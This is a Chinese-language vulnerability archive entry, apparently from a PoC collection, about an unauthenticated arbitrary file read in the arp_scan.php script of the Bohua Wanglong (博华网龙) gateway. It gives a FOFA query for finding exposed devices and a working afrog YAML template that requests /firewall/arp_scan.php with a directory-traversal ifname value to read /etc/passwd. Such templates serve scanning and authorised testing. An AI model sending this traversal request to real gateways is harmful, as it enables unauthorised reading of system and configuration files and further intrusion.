---
title: 'bohuawanglong-arp-scan-fileread: 中科博华网龙网关 arp_scan.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 博华网龙网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bohuawanglong-arp-scan-fileread.yaml
biupoc_url: https://poc.biu.life/ti/Udn5WoWgmt7glhuBJLOVQaNZ5wU0-SWVFyiOhu4LeaStP6yjo5SWC2yPtK31H-PBD43sp9lLVb4DAY_QxT_gnTQd3c33S3I8N_FULHBliYtunhQcGBwQnh9QorzMQd_l0T4vyciWjF9SeIZisiTJzrhPNBSiokU
references:
- https://www.gm7.org/archives/32778
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2015-0105683
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99-cmd.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# bohuawanglong-arp-scan-fileread: 中科博华网龙网关 arp_scan.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Udn5WoWgmt7glhuBJLOVQaNZ5wU0-SWVFyiOhu4LeaStP6yjo5SWC2yPtK31H-PBD43sp9lLVb4DAY_QxT_gnTQd3c33S3I8N_FULHBliYtunhQcGBwQnh9QorzMQd_l0T4vyciWjF9SeIZisiTJzrhPNBSiokU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：博华网龙网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="博华网龙"中科博华网龙网关 arp_scan.php 任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。

## PoC

```yaml
id: bohuawanglong-arp-scan-fileread
info:
  name: 中科博华网龙网关 arp_scan.php 任意文件读取漏洞
  author: Superhero
  severity: high
  description: |-
    fofa: title="博华网龙"
    中科博华网龙网关 arp_scan.php 任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。
  reference:
    - https://mp.weixin.qq.com/s/1GaVAZLcHXVRLUPCdPnBVw
  tags: bohuawanglong,fileread,arpscan
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /firewall/arp_scan.php?ifname=/../../../../../etc/passwd
    expression: response.status == 200 && response.body.bcontains(b'sshd:x') && response.body.bcontains(b'/sbin/nologin')
expression: r0()
```

独立文件：[`pocs/2025/2025_bohuawanglong-arp-scan-fileread-中科博华网龙网关-arp-scan-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_bohuawanglong-arp-scan-fileread-中科博华网龙网关-arp-scan-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bohuawanglong-arp-scan-fileread.yaml
- https://www.gm7.org/archives/32778
- http://wooyun.2xss.cc/bug_detail.php?wybug_id=wooyun-2015-0105683
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99-cmd.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/1932214870562047555
